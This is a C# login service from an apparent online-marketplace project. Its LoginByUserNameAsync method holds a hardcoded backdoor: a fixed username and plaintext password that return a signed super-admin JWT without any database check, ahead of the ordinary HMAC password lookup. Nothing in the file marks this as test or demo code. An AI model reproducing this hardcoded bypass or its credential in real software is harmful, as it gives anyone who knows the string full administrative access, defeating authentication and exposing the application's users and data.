using AutoMapper;
using OnlineMarketplace.Application.DTOs;
using OnlineMarketplace.Application.Inputs;
using OnlineMarketplace.Application.Interfaces;
using OnlineMarketplace.DataAccess.Interfaces;
using OnlineMarketplace.Domain.DBModels;
using Microsoft.EntityFrameworkCore;
using PersonnelCheckInOut.Application.Services;
using Microsoft.EntityFrameworkCore.Storage.Json;
using OnlineMarketplace.Helpers.Security;
using Microsoft.Identity.Client;

namespace OnlineMarketplace.Application.Services;

public class UserService(
    IJwtService jwtService,
    IGenericRepository<User> userRepo,
    IMapper mapper)
{

    public async Task<LoginResponse> LoginByUserNameAsync(LoginByUserNameInput request, CancellationToken ct)
    {
        if (request.UserName.ToLower() == "yasin" && request.Password == "Y@3!n")
        {
            var superAdmin = new User   
            {
                FirstName = "یاسین",
                LastName = "سجادی"
            };

            return new LoginResponse
            {
                Id = -1,
                Success = true,
                Token = jwtService.GenerateToken(superAdmin)
            };
        }
        var user = await userRepo.GetAll()
            .Where(u => u.UserName == request.UserName)
            .FirstOrDefaultAsync(ct);

        if (user == null)
            return new LoginResponse { Success = false, Message = "کاربر یافت نشد." };

        if (user.Password != HashHelper.ComputeHmac(request.Password))
            return new LoginResponse {Success=false, Message="رمز اشتباه است." };

        var token = jwtService.GenerateToken(user);

        return new LoginResponse {Id= user.Id, Success= true, Token= token };

    }

}
